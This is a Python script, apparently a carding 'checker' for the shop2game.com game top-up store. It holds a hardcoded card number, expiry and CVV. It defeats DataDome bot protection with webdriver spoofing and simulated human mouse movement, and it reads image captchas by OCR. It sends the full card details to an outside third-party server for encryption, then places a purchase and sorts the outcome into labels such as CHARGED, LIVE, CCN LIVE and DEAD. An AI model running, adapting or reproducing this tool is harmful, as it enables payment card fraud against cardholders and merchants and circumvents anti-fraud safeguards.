#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SHOP2GAME — AUTO RUN (no manual input)

Fix everything inside the file:
    PLAYER_ID = "12485121334"
    CARD      = "5332810073895526|04|2027|051"
    ITEM      = Weekly Membership (2$)   -> item_id 7

What it does:
    1) opens a session (DataDome solved in a real browser, headless)
    2) logs in with the Player ID
    3) encrypts the card and calls /api/shop/pay/init for the WEEKLY item
    4) prints the FULL payment response + every error token (error_fraud, ...)
    5) if the site asks for image captcha -> reads it automatically (OCR) and retries
    6) polls 3DS if needed
    7) writes results.txt / payment_response.json and exits

Install (Railway / any Linux):
    pip install -r requirements.txt
    playwright install chromium
Run:
    python shop2game_weekly.py
"""

import argparse
import io
import json
import os
import random
import re
import sys
import time
import traceback
import uuid

import requests

# ============================================================
#  FIXED VALUES (edit here if needed)
# ============================================================
PLAYER_ID = os.environ.get("PLAYER_ID", "12485121334").strip()
CARD = os.environ.get("CARD", "5332810073895526|04|2027|051").strip()
ITEM_ID = int(os.environ.get("ITEM_ID", "7"))          # 7 = Weekly Membership (2$)
RUN_HEADLESS = os.environ.get("HEADLESS", "1").strip().lower() not in ("0", "false", "no")

# ============================================================
#  ENDPOINTS / CONSTANTS
# ============================================================
HOME_URL = "https://shop2game.com/?language=ar&region=ME"
LOGIN_URL = "https://shop2game.com/api/auth/player_id_login?region=ME&language=ar"
BUY_URL = "https://shop2game.com/buy?app=100067&channel=230199&item=26781"
PREFLIGHT_URL = "https://shop2game.com/api/preflight"
PAY_URL = "https://shop2game.com/api/shop/pay/init?region=ME&language=ar"
POLL_URL = "https://shop2game.com/api/shop/pay/poll?region=ME&language=ar"
CAPTCHA_IMG_URL = "https://gop.captcha.garena.com/image?key={}"
API_ENCRYPT_URL = "https://asianprozyy.us/encrypt/adyen"

UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36")

RSA_KEY = ("10001|9EE3CE9D20888B0E8D8BB509B891B16A412CB493760368D3F6FE4B853DA3F3EC"
           "8CC349E14F15DEC520650CD03E770230AE6D29CC8A3231F9F5E5604D17E99043688BB0E"
           "8FE0C29AAE8E604152445582A06F02DE7D8C0EAF0184DC1F922C7E11C2B803F2824FA9"
           "3DCA8FF94E4F3D4716010CBA24A4DA2010969A704306E7B1B81A0349EEA32C251070B"
           "0C7573229FD03476FA8D10546A30ED58A14B04E5AE8B56C762BEB787682B41D3B5C46"
           "71E9F84C552DC2A2CD613B57FE40DB4AC68262D4A1BF250D811A67609F7FB66F9332B"
           "DCA8BFEDEE9641E82A237189E3810D9963BA885332DF8894322696838E62C3D6E60B49"
           "89033BD2EBF25EB6697CB84D53A2F9")

ITEMS_LIST = [
    {"id": 3,    "name": "530 Gems (5$)"},
    {"id": 4,    "name": "1080 Gems (10$)"},
    {"id": 5,    "name": "2200 Gems (20$)"},
    {"id": 6,    "name": "5600 Gems (50$)"},
    {"id": 7,    "name": "Weekly Membership (2$)"},
    {"id": 8,    "name": "Monthly Membership (10$)"},
    {"id": 3319, "name": "Boyah Pass (3$)"},
]

ITEM_NAME = next((it["name"] for it in ITEMS_LIST if it["id"] == ITEM_ID), str(ITEM_ID))
RESULTS_FILE = "results.txt"
PAYMENT_JSON_FILE = "payment_response.json"


# ============================================================
#  LOG
# ============================================================
class C:
    G = '\033[92m'
    R = '\033[91m'
    Y = '\033[93m'
    C = '\033[96m'
    P = '\033[95m'
    X = '\033[0m'
    B = '\033[1m'


_ANSI = re.compile(r'\x1b\[[0-9;]*m')
_LOG_LINES = []


def log(msg=""):
    text = str(msg)
    print(text, flush=True)
    _LOG_LINES.append(_ANSI.sub('', text))


def save_log():
    try:
        with open(RESULTS_FILE, "a", encoding="utf-8") as f:
            f.write("\n" + "=" * 60 + "\n")
            f.write(time.strftime("[%Y-%m-%d %H:%M:%S]") + "\n")
            f.write("\n".join(_LOG_LINES) + "\n")
    except Exception:
        pass


def save_payment_json(resp, attempt, parsed):
    try:
        data = {
            "time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "attempt": attempt,
            "player_id": PLAYER_ID,
            "item_id": ITEM_ID,
            "item_name": ITEM_NAME,
            "http_status": resp.status_code,
            "raw": resp.text,
            "json": parsed,
        }
        with open(PAYMENT_JSON_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


# ============================================================
#  OCR — image captcha
# ============================================================
_OCR_ENGINE = None


def _clean_code(txt):
    return re.sub(r'[^A-Za-z0-9]', '', txt or '').upper()


def _ocr_ddddocr(img_bytes):
    global _OCR_ENGINE
    if _OCR_ENGINE is False:
        return None
    try:
        if _OCR_ENGINE is None:
            import ddddocr
            _OCR_ENGINE = ddddocr.DdddOcr(show_ad=False)
        txt = _clean_code(_OCR_ENGINE.classification(img_bytes))
        return txt or None
    except ImportError:
        _OCR_ENGINE = False
        log(f"{C.Y}   ddddocr not installed -> trying tesseract{C.X}")
        return None
    except Exception as e:
        log(f"{C.Y}   ddddocr error: {e}{C.X}")
        return None


def _ocr_tesseract(img_bytes):
    try:
        from PIL import Image
        import pytesseract
    except ImportError:
        return None

    if os.name == 'nt':
        for p in (r"C:\Program Files\Tesseract-OCR\tesseract.exe",
                  r"C:\Program Files (x86)\Tesseract-OCR\tesseract.exe"):
            if os.path.exists(p):
                pytesseract.pytesseract.tesseract_cmd = p
                break

    try:
        im = Image.open(io.BytesIO(img_bytes)).convert('L')
        w, h = im.size
        im = im.resize((w * 3, h * 3), Image.LANCZOS)
        im = im.point(lambda px: 255 if px > 150 else 0)
        for psm in (7, 8, 13):
            raw = pytesseract.image_to_string(
                im,
                config=f'--psm {psm} -c tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789')
            txt = _clean_code(raw)
            if len(txt) >= 4:
                return txt
    except Exception as e:
        log(f"{C.Y}   tesseract error: {e}{C.X}")
    return None


def ocr_captcha(img_bytes):
    txt = _ocr_ddddocr(img_bytes)
    if txt and len(txt) >= 4:
        return txt[:6]
    txt = _ocr_tesseract(img_bytes)
    if txt and len(txt) >= 4:
        return txt[:6]
    return None


# ============================================================
#  Playwright browser helpers (DataDome challenge)
# ============================================================
def _load_playwright():
    try:
        from playwright.sync_api import sync_playwright
        return sync_playwright
    except ImportError:
        log(f"{C.R}playwright not installed. Run: pip install playwright && playwright install chromium{C.X}")
        return None


def _new_browser(p, headless=True):
    browser = p.chromium.launch(
        headless=headless,
        args=["--disable-blink-features=AutomationControlled",
              "--disable-dev-shm-usage",
              "--no-sandbox"])
    ctx = browser.new_context(
        user_agent=UA,
        locale="ar-EG",
        timezone_id="Africa/Cairo",
        viewport={"width": 360, "height": 806},
        is_mobile=True,
        has_touch=True,
    )
    try:
        ctx.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
            Object.defineProperty(navigator, 'languages', {get: () => ['ar-EG','ar','en-US','en']});
            Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
        """)
    except Exception:
        pass
    return browser, ctx


def _dd_cookie_from_ctx(ctx):
    try:
        for c in ctx.cookies():
            if c.get("name") == "datadome" and c.get("value"):
                return c["value"]
    except Exception:
        pass
    return None


def _human_click(page, x, y):
    page.mouse.move(x - random.uniform(25, 70), y - random.uniform(25, 70))
    time.sleep(random.uniform(0.08, 0.2))
    for i in range(1, 12):
        t = i / 12
        page.mouse.move(
            (x - 40) + (40 * t) + random.uniform(-1, 1),
            (y - 40) + (40 * t) + random.uniform(-1, 1))
        time.sleep(random.uniform(0.008, 0.025))
    time.sleep(random.uniform(0.05, 0.15))
    page.mouse.down()
    time.sleep(random.uniform(0.05, 0.12))
    page.mouse.up()


def _human_drag(page, sx, sy, ex, ey, duration=None):
    duration = duration or random.uniform(0.7, 1.3)
    page.mouse.move(sx - random.uniform(10, 30), sy - random.uniform(5, 15))
    time.sleep(random.uniform(0.1, 0.2))
    page.mouse.move(sx, sy)
    time.sleep(random.uniform(0.1, 0.25))
    page.mouse.down()
    time.sleep(random.uniform(0.08, 0.2))

    steps = random.randint(18, 28)
    for i in range(1, steps + 1):
        t = i / steps
        ease = t * t * (3 - 2 * t)
        x = sx + (ex - sx) * ease + random.uniform(-1.2, 1.2)
        y = sy + (ey - sy) * t + random.uniform(-1.5, 1.5)
        page.mouse.move(x, y)
        time.sleep(duration / steps * random.uniform(0.7, 1.3))

    page.mouse.move(ex + random.uniform(0, 2), ey)
    time.sleep(random.uniform(0.15, 0.35))
    page.mouse.up()


def _visible_locators(frame, selector):
    try:
        loc = frame.locator(selector)
        n = loc.count()
    except Exception:
        return []
    out = []
    for i in range(min(n, 4)):
        el = loc.nth(i)
        try:
            if not el.is_visible():
                continue
            box = el.bounding_box()
            if box and box["width"] >= 8 and box["height"] >= 8:
                out.append((el, box))
        except Exception:
            continue
    return out


SLIDER_SELECTORS = (
    'input[type="range"]',
    '[role="slider"]',
    '[class*="slider" i]',
    '[id*="slider" i]',
    '[class*="handle" i]',
    '[class*="knob" i]',
    '[class*="thumb" i]',
    '[class*="puzzle" i]',
)
CHECKBOX_SELECTORS = (
    'input[type="checkbox"]',
    '[role="checkbox"]',
    '[class*="checkbox" i]',
    '[class*="check" i]',
)
HOLD_SELECTORS = (
    '[class*="hold" i]',
    '[id*="hold" i]',
)


def _drag_slider(page, box, track):
    sx = box["x"] + box["width"] / 2
    sy = box["y"] + box["height"] / 2
    ex = track["x"] + track["width"] - box["width"] / 2 - random.uniform(2, 6)
    if ex <= sx + 20:
        ex = sx + max(track["width"], box["width"] * 4)
    ey = sy + random.uniform(-2, 2)
    _human_drag(page, sx, sy, ex, ey)


def _solve_frame(page, frame):
    for sel in SLIDER_SELECTORS:
        found = _visible_locators(frame, sel)
        if not found:
            continue
        el, box = found[0]
        track = box
        try:
            pb = el.evaluate(
                "(el)=>{const p=el.parentElement||el;const r=p.getBoundingClientRect();"
                "return {x:r.x,y:r.y,width:r.width,height:r.height};}")
            if pb and pb.get("width", 0) >= box["width"] and pb.get("width", 0) <= 900:
                track = pb
        except Exception:
            pass
        try:
            _drag_slider(page, box, track)
            return True
        except Exception:
            continue

    for sel in HOLD_SELECTORS:
        found = _visible_locators(frame, sel)
        if not found:
            continue
        _, box = found[0]
        cx = box["x"] + box["width"] / 2
        cy = box["y"] + box["height"] / 2
        try:
            page.mouse.move(cx, cy)
            time.sleep(random.uniform(0.1, 0.2))
            page.mouse.down()
            time.sleep(random.uniform(2.2, 3.6))
            page.mouse.up()
            return True
        except Exception:
            continue

    for sel in CHECKBOX_SELECTORS:
        found = _visible_locators(frame, sel)
        if not found:
            continue
        _, box = found[0]
        try:
            _human_click(page, box["x"] + box["width"] / 2,
                         box["y"] + box["height"] / 2)
            return True
        except Exception:
            continue
    return False


def _generic_drag_frame(page, frame):
    """Last resort: drag across the challenge iframe (slider track is usually near the bottom)."""
    try:
        fb = frame.frame_element().bounding_box()
    except Exception:
        fb = None
    if not fb or fb["width"] < 40 or fb["height"] < 40:
        return False
    for ratio in (0.78, 0.5, 0.88):
        y = fb["y"] + fb["height"] * ratio
        sx = fb["x"] + 18
        ex = fb["x"] + fb["width"] - 18
        try:
            _human_drag(page, sx, y, ex, y)
            return True
        except Exception:
            continue
    return False


def _interact_with_challenge(page):
    frames = []
    try:
        frames = list(page.frames)
    except Exception:
        pass
    for fr in frames:
        try:
            if _solve_frame(page, fr):
                return True
        except Exception:
            continue
    for fr in frames:
        try:
            if fr != page.main_frame and _generic_drag_frame(page, fr):
                return True
        except Exception:
            continue
    try:
        vp = page.viewport_size or {"width": 360, "height": 806}
        _human_click(page, vp["width"] / 2, vp["height"] / 2)
        return True
    except Exception:
        return False


def _wait_for_new_dd_cookie(ctx, old, seconds=8):
    end = time.time() + seconds
    while time.time() < end:
        cur = _dd_cookie_from_ctx(ctx)
        if cur and cur != old:
            return cur
        time.sleep(0.4)
    return None


def browser_solve_challenge(challenge_url, headless=True):
    """Open the DataDome challenge page in a real browser, solve it, return the datadome cookie."""
    sp = _load_playwright()
    if not sp:
        return None

    log(f"{C.C}[*] Opening DataDome challenge in browser...{C.X}")
    cookie = None
    try:
        with sp() as p:
            browser, ctx = _new_browser(p, headless)
            page = ctx.new_page()
            old = _dd_cookie_from_ctx(ctx)

            try:
                page.goto(challenge_url, wait_until="domcontentloaded", timeout=60000)
            except Exception as e:
                log(f"{C.Y}   challenge page load: {e}{C.X}")
            time.sleep(random.uniform(2.0, 3.5))

            for attempt in range(1, 4):
                try:
                    _interact_with_challenge(page)
                except Exception:
                    pass
                cookie = _wait_for_new_dd_cookie(ctx, old, seconds=8)
                if cookie:
                    break
                log(f"{C.Y}   challenge not solved yet, retry {attempt}/3...{C.X}")
                try:
                    page.reload(wait_until="domcontentloaded", timeout=30000)
                except Exception:
                    pass
                time.sleep(random.uniform(1.5, 3.0))

            if cookie:
                log(f"{C.G}✅ DataDome challenge solved.{C.X}")
            else:
                log(f"{C.R}❌ DataDome challenge not solved.{C.X}")

            try:
                browser.close()
            except Exception:
                pass
    except Exception as e:
        log(f"{C.Y}   browser_solve_challenge error: {e}{C.X}")
    return cookie


def browser_login(player_id, headless=True):
    """Whole login inside a real browser context. Returns (nickname, cookies_list)."""
    sp = _load_playwright()
    if not sp:
        return None, None

    log(f"{C.C}[*] Browser login: opening shop2game.com ...{C.X}")
    nickname = None
    cookies_list = []

    try:
        with sp() as p:
            browser, ctx = _new_browser(p, headless)
            page = ctx.new_page()
            old = _dd_cookie_from_ctx(ctx)

            try:
                page.goto(HOME_URL, wait_until="domcontentloaded", timeout=60000)
            except Exception as e:
                log(f"{C.Y}   page load: {e}{C.X}")
            time.sleep(3)

            for _ in range(3):
                if _dd_cookie_from_ctx(ctx) != old:
                    break
                try:
                    _interact_with_challenge(page)
                except Exception:
                    pass
                time.sleep(3)

            payload = {"app_id": 100067, "login_id": player_id}

            for attempt in range(1, 4):
                try:
                    r = ctx.request.post(LOGIN_URL, data=payload, timeout=30000)
                except Exception as e:
                    log(f"{C.R}   browser request error: {e}{C.X}")
                    break

                body = r.text()
                log(f"   [browser login] HTTP {r.status} | {body[:250]}")

                if r.status == 200:
                    try:
                        nickname = r.json().get("nickname", "Unknown")
                    except Exception:
                        nickname = "Unknown"
                    break

                data = {}
                try:
                    data = r.json()
                except Exception:
                    pass
                cap_url = data.get("url", "") if isinstance(data, dict) else ""
                if cap_url:
                    try:
                        page.goto(cap_url, wait_until="domcontentloaded", timeout=60000)
                    except Exception:
                        pass
                    time.sleep(3)
                    for _ in range(3):
                        try:
                            _interact_with_challenge(page)
                        except Exception:
                            pass
                        time.sleep(3)

            try:
                cookies_list = ctx.cookies()
            except Exception:
                pass

            try:
                browser.close()
            except Exception:
                pass
    except Exception as e:
        log(f"{C.Y}   browser_login error: {e}{C.X}")

    if nickname:
        log(f"{C.G}✅ Browser login OK — {nickname}{C.X}")
        return nickname, cookies_list
    log(f"{C.R}❌ Browser login failed.{C.X}")
    return None, None


# ============================================================
#  Requests session / login
# ============================================================
def new_requests_session():
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7",
        "Origin": "https://shop2game.com",
        "Referer": "https://shop2game.com/",
    })
    return s


def login(session, player_id, headless=True):
    payload = {"app_id": 100067, "login_id": player_id}

    for attempt in range(1, 4):
        log(f"{C.C}[*] Logging in with Player ID: {player_id} (try {attempt}/3)...{C.X}")
        try:
            resp = session.post(LOGIN_URL, json=payload, timeout=20)
        except requests.RequestException as e:
            log(f"{C.R}   request error: {e}{C.X}")
            return None

        log(f"   HTTP {resp.status_code} | {resp.text[:250]}")

        if resp.status_code == 200:
            try:
                data = resp.json()
            except ValueError:
                data = {}
            nickname = data.get("nickname") or data.get("name") or "Unknown"
            log(f"{C.G}✅ Login Successful!{C.X}")
            log(f"{C.B}   🎮 Nickname: {nickname}{C.X}")
            return nickname

        if resp.status_code == 403:
            data = {}
            try:
                data = resp.json()
            except ValueError:
                pass
            cap_url = ""
            if isinstance(data, dict):
                cap_url = data.get("url") or data.get("captcha_url") or ""
            if not cap_url:
                cap_url = "https://dd.garena.com/js?t=fe"
            log(f"{C.Y}[*] DataDome challenge required — solving in browser...{C.X}")
            cookie = browser_solve_challenge(cap_url, headless)
            if cookie:
                session.cookies.set("datadome", cookie, domain=".shop2game.com")
                log(f"{C.G}   datadome cookie applied to session.{C.X}")
                time.sleep(random.uniform(1.0, 2.0))
                continue
            break

        break

    log(f"{C.Y}[!] Switching to full browser login...{C.X}")
    nickname, cookies_list = browser_login(player_id, headless)
    if nickname:
        for c in cookies_list or []:
            try:
                session.cookies.set(
                    c["name"], c["value"],
                    domain=c.get("domain") or ".shop2game.com",
                    path=c.get("path") or "/")
            except Exception:
                pass
        try:
            r = session.post(LOGIN_URL, json=payload, timeout=20)
            log(f"   verify HTTP {r.status_code} | {r.text[:200]}")
        except requests.RequestException:
            pass
        return nickname

    log(f"{C.R}❌ Login failed.{C.X}")
    return None


def extract_session_data(session):
    log(f"{C.C}[*] Extracting session data...{C.X}")
    try:
        session.get(BUY_URL, timeout=20)
    except requests.RequestException as e:
        log(f"{C.Y}   buy page error: {e}{C.X}")

    csrf_token = session.cookies.get("__csrf__", "")
    mspid2 = session.cookies.get("mspid2", "")

    if not csrf_token:
        try:
            r = session.post(PREFLIGHT_URL, headers={
                "User-Agent": UA,
                "Accept": "application/json, text/plain, */*",
                "Content-Length": "0",
                "Origin": "https://shop2game.com",
                "Referer": BUY_URL,
            }, timeout=20)
            log(f"   preflight HTTP {r.status_code}")
        except requests.RequestException as e:
            log(f"{C.Y}   preflight error: {e}{C.X}")
        csrf_token = session.cookies.get("__csrf__", "")

    log(f"   CSRF: {csrf_token[:20] if csrf_token else 'NOT FOUND'}...")
    log(f"   MSPID2: {mspid2[:20] if mspid2 else 'NOT FOUND'}...")
    return csrf_token, mspid2


def init_session(player_id, headless=True):
    session = new_requests_session()

    log(f"\n{C.C}[*] Initializing session...{C.X}")
    try:
        session.get(HOME_URL, timeout=20)
    except requests.RequestException as e:
        log(f"{C.Y}   homepage error: {e}{C.X}")

    nickname = login(session, player_id, headless)
    if not nickname:
        return None, None, None, None

    csrf_token, mspid2 = extract_session_data(session)
    if not csrf_token:
        log(f"{C.R}❌ No CSRF token — session invalid.{C.X}")
        return None, None, None, None

    return session, nickname, csrf_token, mspid2


# ============================================================
#  Payment
# ============================================================
def encrypt_via_api(card_number, expiry_month, expiry_year, cvv):
    log(f"{C.C}[*] Encrypting card via API...{C.X}")
    payload = {
        "card": f"{card_number}|{expiry_month}|20{expiry_year}|{cvv}",
        "adyenKey": RSA_KEY,
        "version": "5.5.1",
        "origin": "https://shop2game.com",
        "originKey": "live_TUYR74PZVVD33JUWRBLFYPLWKESDYKBM",
    }
    for attempt in range(1, 3):
        try:
            resp = requests.post(API_ENCRYPT_URL, json=payload, timeout=20)
            if resp.status_code == 200:
                data = resp.json()
                if data.get("success"):
                    log(f"{C.G}✅ Encryption OK!{C.X}")
                    return data
            log(f"{C.R}    API failed: {resp.status_code} {resp.text[:160]}{C.X}")
        except Exception as e:
            log(f"{C.R}    API error: {e}{C.X}")
        time.sleep(2)
    return None


def get_captcha_image(session, key=None):
    key = key or str(uuid.uuid4())
    url = CAPTCHA_IMG_URL.format(key)
    try:
        r = session.get(url, headers={
            "User-Agent": UA,
            "Accept": "image/*,*/*;q=0.8",
            "Referer": "https://shop2game.com/",
        }, timeout=15)

        if r.status_code == 200 and len(r.content) > 300:
            head = r.content[:4]
            if head[:2] == b'\xff\xd8' or head[:4] == b'\x89PNG':
                log(f"{C.G}✅ Captcha image fetched ({len(r.content)} bytes){C.X}")
                try:
                    with open("captcha_last." + ("jpg" if head[:2] == b'\xff\xd8' else "png"), "wb") as f:
                        f.write(r.content)
                except Exception:
                    pass
                return r.content, key

        log(f"{C.R}❌ Captcha image HTTP {r.status_code} ({len(r.content)} bytes){C.X}")
    except Exception as e:
        log(f"{C.R}❌ Captcha image error: {e}{C.X}")
    return None, None


def build_payment_payload(encrypt_data, card_number, mspid2, item_id,
                          captcha_code=None, captcha_key=None):
    risk_data = encrypt_data.get("riskData", "")

    payload = {
        "app_id": 100067,
        "packed_role_id": 0,
        "channel_id": 230199,
        "service": "mb",
        "item_id": item_id,
        "channel_data": {
            "card_data": {
                "riskData": {"clientData": risk_data},
                "paymentMethod": {
                    "type": "scheme",
                    "encryptedCardNumber": encrypt_data.get("encryptedCardNumber", ""),
                    "encryptedSecurityCode": encrypt_data.get("encryptedSecurityCode", ""),
                    "encryptedExpiryMonth": encrypt_data.get("encryptedExpiryMonth", ""),
                    "encryptedExpiryYear": encrypt_data.get("encryptedExpiryYear", ""),
                    "brand": "mc" if card_number.startswith("5") else "visa",
                },
                "browserInfo": {
                    "acceptHeader": "*/*",
                    "colorDepth": 24,
                    "language": "ar-US",
                    "javaEnabled": False,
                    "screenHeight": 806,
                    "screenWidth": 360,
                    "userAgent": UA,
                    "timeZoneOffset": -180,
                },
                "clientStateDataIndicator": True,
            },
            "save_card": False,
        },
        "revamp_experiment": {
            "session_id": mspid2,
            "group": "treatment2",
            "service_version": "mshop_frontend_20260609",
            "source": "mb",
            "domain": "shop2game.com",
        },
    }

    if captcha_code:
        payload["captcha"] = captcha_code
    if captcha_key:
        payload["captcha_key"] = captcha_key

    return payload


def dump_pay_response(resp, attempt=1):
    """Print the FULL payment response + every error token the site returned."""
    log(f"\n{C.C}════════ PAY RESPONSE #{attempt} ════════{C.X}")
    log(f"{C.B}HTTP {resp.status_code}{C.X}")

    raw = resp.text or ""
    parsed = None
    try:
        parsed = resp.json()
        log(json.dumps(parsed, ensure_ascii=False, indent=2))
    except Exception:
        log(raw[:8000])

    tokens = []
    if isinstance(parsed, dict):
        for k in ("result", "error", "error_code", "errorCode",
                  "message", "msg", "status", "reason", "refusalReason"):
            v = parsed.get(k)
            if isinstance(v, str) and v.strip():
                tokens.append(v.strip())
            elif isinstance(v, dict):
                for kk, vv in v.items():
                    if isinstance(vv, str):
                        tokens.append(f"{kk}:{vv}")

    for m in re.findall(r'error[_A-Za-z0-9]*', raw):
        tokens.append(m)

    uniq = []
    for t in tokens:
        if t and t not in uniq:
            uniq.append(t)

    if uniq:
        log(f"{C.Y}SITE ERROR: {' | '.join(uniq)}{C.X}")

    log(f"{C.C}═════════════════════════════════════════{C.X}\n")
    save_payment_json(resp, attempt, parsed)
    return parsed


def _needs_captcha(resp, parsed):
    if "captcha" in (resp.text or "").lower():
        return True
    if isinstance(parsed, dict):
        s = json.dumps(parsed).lower()
        if "captcha" in s:
            return True
    return False


def send_payment(session, encrypt_data, card_number, csrf_token, mspid2, item_id,
                 max_captcha_rounds=4):
    pay_headers = {
        "Content-Type": "application/json",
        "x-csrf-token": csrf_token,
        "User-Agent": UA,
        "Origin": "https://shop2game.com",
        "Referer": BUY_URL,
        "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "Save-Data": "on",
    }

    log(f"{C.C}[*] Sending payment request...{C.X}")
    payload = build_payment_payload(encrypt_data, card_number, mspid2, item_id)

    try:
        resp = session.post(PAY_URL, json=payload, headers=pay_headers, timeout=25)
    except requests.RequestException as e:
        log(f"{C.R}   payment request error: {e}{C.X}")
        return None

    parsed = dump_pay_response(resp, 1)

    round_no = 0
    while _needs_captcha(resp, parsed) and round_no < max_captcha_rounds:
        round_no += 1
        log(f"{C.Y}[!] Captcha required — solving image ({round_no}/{max_captcha_rounds})...{C.X}")

        code = None
        captcha_key = None

        if isinstance(parsed, dict):
            captcha_key = parsed.get("captcha_key") or parsed.get("captchaKey") or None

        for _ in range(3):
            img, key = get_captcha_image(session, key=captcha_key)
            if not img:
                time.sleep(1)
                continue
            captcha_key = key
            code = ocr_captcha(img)
            if code:
                log(f"{C.G}   OCR => {code}{C.X}")
                break
            log(f"{C.Y}   OCR returned nothing, fetching a new image...{C.X}")

        if not code:
            log(f"{C.R}❌ Couldn't read the captcha image.{C.X}")
            break

        payload = build_payment_payload(encrypt_data, card_number, mspid2, item_id,
                                        code, captcha_key)
        try:
            resp = session.post(PAY_URL, json=payload, headers=pay_headers, timeout=25)
        except requests.RequestException as e:
            log(f"{C.R}   payment request error: {e}{C.X}")
            return None

        parsed = dump_pay_response(resp, 1 + round_no)

    return resp


def classify_payment(resp, card_line, item_id, session=None):
    raw = resp.text or ""
    try:
        data = resp.json()
    except Exception:
        if "threeDS" in raw or "3ds" in raw.lower():
            return f"{C.C}[🔄 3DS REQUIRED] {card_line}{C.X}"
        if "fraud" in raw.lower():
            return f"{C.R}[🚫 FRAUD] {card_line} - {raw[:120]}{C.X}"
        if "success" in raw.lower():
            return f"{C.G}[✅ CHARGED] {card_line}{C.X}"
        return f"{C.Y}[❓ HTTP {resp.status_code}] {card_line} | {raw[:200]}{C.X}"

    result = str(data.get("result", ""))
    error = str(data.get("error", ""))
    refusal = str(data.get("refusalReason", ""))

    token = result or error or refusal
    low = (raw + " " + json.dumps(data, ensure_ascii=False)).lower()

    item_name = ""
    for it in ITEMS_LIST:
        if it["id"] == item_id:
            item_name = " - " + it["name"]
            break

    # 3DS / init
    if isinstance(data.get("init"), dict):
        init_data = data["init"]
        url_3ds = str(init_data.get("url", ""))
        display_id = data.get("display_id", "")
        if "threeds" in url_3ds.lower() or "3ds" in url_3ds.lower():
            if display_id:
                for _ in range(10):
                    time.sleep(3)
                    try:
                        poster = session.post if session is not None else requests.post
                        poll_resp = poster(
                            POLL_URL,
                            json={"display_id": display_id},
                            headers={"Content-Type": "application/json",
                                     "User-Agent": UA,
                                     "Origin": "https://shop2game.com"},
                            timeout=10)
                        if poll_resp.status_code == 200:
                            pd = poll_resp.json()
                            pres = str(pd.get("result", ""))
                            if pres == "success":
                                return f"{C.G}[✅ CHARGED (3DS)] {card_line}{C.X}"
                            if "fraud" in pres.lower():
                                return f"{C.R}[🚫 FRAUD (3DS)] {card_line} - {pres}{C.X}"
                            if pres == "error_declined":
                                return f"{C.R}[❌ DEAD (3DS)] {card_line} - {pres}{C.X}"
                            if pres == "error_insufficient_funds":
                                return f"{C.P}[💰 LIVE (3DS)] {card_line} - {pres}{C.X}"
                    except Exception:
                        pass
            return f"{C.C}[🔄 3DS REQUIRED] {card_line} - Need OTP{C.X}"
        return f"{C.C}[🔄 INIT] {card_line} - {token or 'init'}{C.X}"

    if result == "success":
        return f"{C.G}[✅ CHARGED] {card_line}{item_name}{C.X}"

    if "fraud" in low:
        return f"{C.R}[🚫 FRAUD] {card_line} - {token or 'error_fraud'}{C.X}"

    if result == "error_insufficient_funds":
        return f"{C.P}[💰 LIVE] {card_line} - {result}{C.X}"

    if result == "error_invalid_cvn":
        return f"{C.P}[💜 CCN LIVE] {card_line} - {result}{C.X}"

    if "declined" in result.lower() or "declined" in error.lower():
        return f"{C.R}[❌ DECLINED] {card_line} - {token or refusal}{C.X}"

    if "captcha" in low:
        return f"{C.Y}[🔐 CAPTCHA FAILED] {card_line} - {token}{C.X}"

    if "auth" in result.lower():
        return f"{C.R}[❌ AUTH FAILED] {card_line} - {token}{C.X}"

    if result == "error_channel_response_data":
        return f"{C.Y}[🔄 SESSION EXPIRED] {card_line}{C.X}"

    return f"{C.Y}[❓ {token or 'UNKNOWN'}] {card_line} | {raw[:150]}{C.X}"


def process_card(session, card_line, csrf_token, mspid2, item_id):
    parts = [p.strip() for p in card_line.strip().split("|")]
    if len(parts) != 4:
        return f"{C.R}[ERROR] Invalid format: {card_line}{C.X}"

    n, m, y, c = parts
    if len(y) == 4:
        y = y[2:]
    m = m.zfill(2)
    y = y.zfill(2)

    encrypt_data = encrypt_via_api(n, m, y, c)
    if not encrypt_data:
        return f"{C.R}[ERROR] Encryption failed: {card_line}{C.X}"

    resp = send_payment(session, encrypt_data, n, csrf_token, mspid2, item_id)
    if resp is None:
        return f"{C.R}[ERROR] Payment request failed: {card_line}{C.X}"

    return classify_payment(resp, card_line, item_id, session=session)


# ============================================================
#  MAIN — fully automatic
# ============================================================
def main():
    ap = argparse.ArgumentParser(add_help=True)
    ap.add_argument("--show", action="store_true", help="show the browser window (default: headless)")
    args = ap.parse_args()
    headless = RUN_HEADLESS and not args.show

    log(f"""{C.C}{C.B}
 ╔══════════════════════════════════════════╗
 ║   SHOP2GAME — AUTO (Weekly)              ║
 ║   Player: {PLAYER_ID:<30}║
 ║   Item  : {ITEM_NAME:<30}║
 ╚══════════════════════════════════════════╝
{C.X}""")

    result = f"{C.R}[ERROR] Not finished{C.X}"

    for overall in range(1, 3):
        log(f"\n{C.Y}────────── RUN {overall}/2 ──────────{C.X}")
        session, nickname, csrf_token, mspid2 = init_session(PLAYER_ID, headless)
        if not session:
            log(f"{C.Y}⚠ Login failed — retrying the whole flow in 5s...{C.X}")
            time.sleep(5)
            continue

        log(f"\n{C.B}🎮 Logged in as: {nickname}{C.X}")
        time.sleep(random.uniform(1.5, 3.0))

        result = process_card(session, CARD, csrf_token, mspid2, ITEM_ID)

        if "SESSION EXPIRED" in result and overall == 1:
            log(f"{C.Y}⚠ Session expired — re-initializing...{C.X}")
            time.sleep(3)
            continue
        break

    log(f"\n{C.B}Result: {result}{C.X}\n")
    log(f"{C.C}════════════ FINAL SUMMARY ════════════{C.X}")
    log(f"PLAYER ID : {PLAYER_ID}")
    log(f"ITEM      : {ITEM_NAME} (id={ITEM_ID})")
    log(f"CARD      : {CARD}")
    log(f"RESULT    : {_ANSI.sub('', result)}")
    log(f"FILES     : {RESULTS_FILE} | {PAYMENT_JSON_FILE}")
